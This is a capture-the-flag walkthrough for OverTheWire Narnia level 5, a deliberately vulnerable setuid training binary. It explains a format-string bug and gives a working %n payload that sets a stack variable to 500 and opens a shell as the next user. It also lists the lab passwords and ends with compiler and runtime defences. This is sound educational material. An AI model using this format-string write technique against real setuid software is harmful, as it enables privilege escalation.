---
title: "OverTheWire Narnia — Level 5 → 6"
description: "A step by step tutorial for OverTheWire Narnia Level 5 → 6."
pubDate: "2024-06-24"
slug: "overTheWire-Narnia-Level-5-to-6"
category: "Pwn"
series: "narnia"
seriesOrder: 6
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "format-string", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia6.html"
comments: true
readingTime: 5
---

## Login

Use the password from **Level 4 → 5** (in my run it was `faimahchiy`):

```bash
ssh narnia5@narnia.labs.overthewire.org -p 2226
# password: faimahchiy
```

---

## Task

Binary: **`/narnia/narnia5`**

The program uses **`snprintf`** with user input but doesn’t provide a format string — opening up a **format string vulnerability**.

Goal: overwrite variable **`i`** from `1` to **`500`**.
The program even leaks the address of `i`.

---

## Source Code

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main(int argc, char **argv){
    int i = 1;
    char buffer[64];

    snprintf(buffer, sizeof buffer, argv[1]);
    buffer[sizeof(buffer) - 1] = 0;
    printf("Change i's value from 1 -> 500. ");

    if(i==500){
        printf("GOOD\n");
        setreuid(geteuid(), geteuid());
        system("/bin/sh");
    }

    printf("No way...let me give you a hint!\n");
    printf("buffer : [%s] (%d)\n", buffer, strlen(buffer));
    printf("i = %d (%p)\n", i, &i);
    return 0;
}
```

### Key Observations

* `snprintf` directly takes **argv\[1]** as the format string.
* With `%n`, we can write the number of printed characters into an arbitrary memory location.
* Address of `i` is conveniently leaked.

---

## Under the Hood: How `snprintf` Evaluates `%n`

At first glance, `snprintf(buffer, sizeof buffer, argv[1])` looks safer than `sprintf` because it caps writes into `buffer` at 63 characters plus the NUL terminator (`buffer[sizeof(buffer) - 1] = 0`). That bounds check stops a classic stack buffer overflow, yet it does **not** stop a format-string attack.

When `main` calls `snprintf` under the 32-bit x86 cdecl ABI, it pushes three arguments onto the stack (`buffer`, `64`, and `argv[1]`) and calls into `libc`. Because `snprintf` receives no variadic arguments after the format string, any format specifier inside `argv[1]` causes `vfprintf` to walk upward into `main`'s stack frame and interpret existing stack words—including the start of `buffer` itself—as variadic arguments:

```text
Low addresses (top of stack)
+-----------------------------+
| return addr -> main         |
| snprintf args: buf, 64, fmt |
+-----------------------------+
| ... stack slot(s) ...       |  <-- %1$n reads 4-byte ptr from here
| buffer[0..3] = 0xffffd6d0   |      (address of i placed in argv[1])
| buffer[4..63]               |
| i = 1 (at 0xffffd6d0)       |  <-- %n writes 500 here!
+-----------------------------+
High addresses
```

Two runtime details make this exploit work cleanly:

1. **`snprintf` still counts untruncated length for `%n`:** Even though `buffer` stops receiving bytes after 63 characters (`strlen(buffer)` stays `63`), glibc's formatting engine continues tracking how many characters *would* have been emitted for `%496x`. By the time it reaches `%1$n`, the counter equals `4 + 496 = 500`, which is written directly into `i`.
2. **SUID privilege alignment:** `/narnia/narnia5` carries the setuid bit owned by `narnia6`, so the Linux kernel sets `euid = narnia6` while keeping `ruid = narnia5`. Calling `setreuid(geteuid(), geteuid())` promotes the real UID to `narnia6` as well; without it, `/bin/sh` (`dash` on Debian/Ubuntu) would detect `ruid != euid` and drop privileges immediately upon launch.

---

## Companion Inspection (`ltrace` & `readelf`)

Before crafting the payload, you can verify how `snprintf` is invoked and what binary protections are active using standard ELF tools:

* **`ltrace /narnia/narnia5 %x.%x.%x`** shows the exact library call `snprintf(0xffff..., 64, "%x.%x.%x")` and confirms `argv[1]` lands in the format parameter slot. Note that under `ltrace` or `gdb`, the kernel ignores the SUID bit (the process runs strictly as `narnia5`), so you can inspect stack slots safely without expecting a `narnia6` shell.
* **`readelf -h /narnia/narnia5` / `checksec --file=/narnia/narnia5`** lets you check whether PIE, RELRO, or stack canaries are active. Here the compiler also omitted `-D_FORTIFY_SOURCE=2`; under fortified builds, glibc aborts with `*** %n in writable segment detected ***` whenever `%n` appears in a writable format string.

---

## Exploitation Steps

### 1. Confirm vulnerability

```bash
./narnia5 %x.%x.%x
# Change i's value from 1 -> 500...
# buffer : [f7fc5000.30303035.333032e] (26)
# i = 1 (0xffffd6d0)
```

✅ Classic format string issue confirmed.

---

### 2. Locate our write

We want to write **500** into `i` (`0xffffd6d0` in my run).
Trick: prepend the address, then use `%n`.

```bash
./narnia5 $(python3 -c 'print("\xd0\xd6\xff\xff" + "%1$n")')
# segfaults (writes 4 only, because "AAAA" length = 4)
```

So we need **padding**.

---

### 3. Use width specifier to reach 500

Instead of printing just a few chars, we pad output until its length = **500**.

```bash
./narnia5 $(python3 -c 'print("\xd0\xd6\xff\xff" + "%496x%1$n")')
```

---

### 4. Profit

```bash
Change i's value from 1 -> 500. GOOD
whoami
# narnia6
cat /etc/narnia_pass/narnia6
# <next password>
```

---

## Password

From my run:

```
neezoceaeng
```

---

## Quick One-liner

```bash
./narnia5 $(python3 -c 'print("\xd0\xd6\xff\xff" + "%496x%1$n")')
```

---

## Troubleshooting

* **Wrong address?** The leaked `i` may differ each run. Always use the address shown by the program (`i = 1 (0x…)`).
* **Segmentation fault immediately?** Ensure little-endian byte order when injecting address.
* **Not writing 500?** Adjust the padding: `%<value-4>x%1$n`. The 4-byte address prepended at the start of `argv[1]` already advances the format counter by 4 bytes before `%496x` runs.
* **NUL byte in `&i`?** Because `argv[1]` is a C string, if the leaked `(0x...)` address contains `0x00` (such as `0xffffd600`), `snprintf` stops parsing at that NUL byte. Adding or removing a short dummy environment variable shifts the stack frame by a few bytes to avoid `0x00`.
* **Why `ltrace` shows no root/narnia6 shell:** Tracing disables SUID elevation in Linux (`AT_SECURE`), so always run the final exploit directly in your SSH shell.

---

## Defensive Takeaway: Compiler & Runtime Protections

Fixing this bug in C takes one format literal:

```c
snprintf(buffer, sizeof(buffer), "%s", argv[1]);
```

Treating `argv[1]` strictly as data rather than a format specification eliminates `%n` evaluation completely. On modern Linux toolchains, three layers catch or block this mistake even if a developer slips up:

* **Compile-time diagnostics (`-Wformat -Wformat-security`):** GCC and Clang flag non-literal format arguments, and Linux distributions typically enforce `-Werror=format-security` so the binary refuses to compile.
* **`_FORTIFY_SOURCE` (`__snprintf_chk`):** Compiling with `-O2 -D_FORTIFY_SOURCE=2` routes `snprintf` through glibc's checked wrapper, which blocks `%n` if the format string resides in writable memory (such as the stack or heap).
* **ASLR:** Randomizing stack addresses prevents hardcoded stack pointers from working across runs—unless, as in this training binary, the program explicitly prints `&i`.

---

**Congrats 🎉** You just exploited a **format string vulnerability** to overwrite memory. Onward to **Level 6 → 7**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

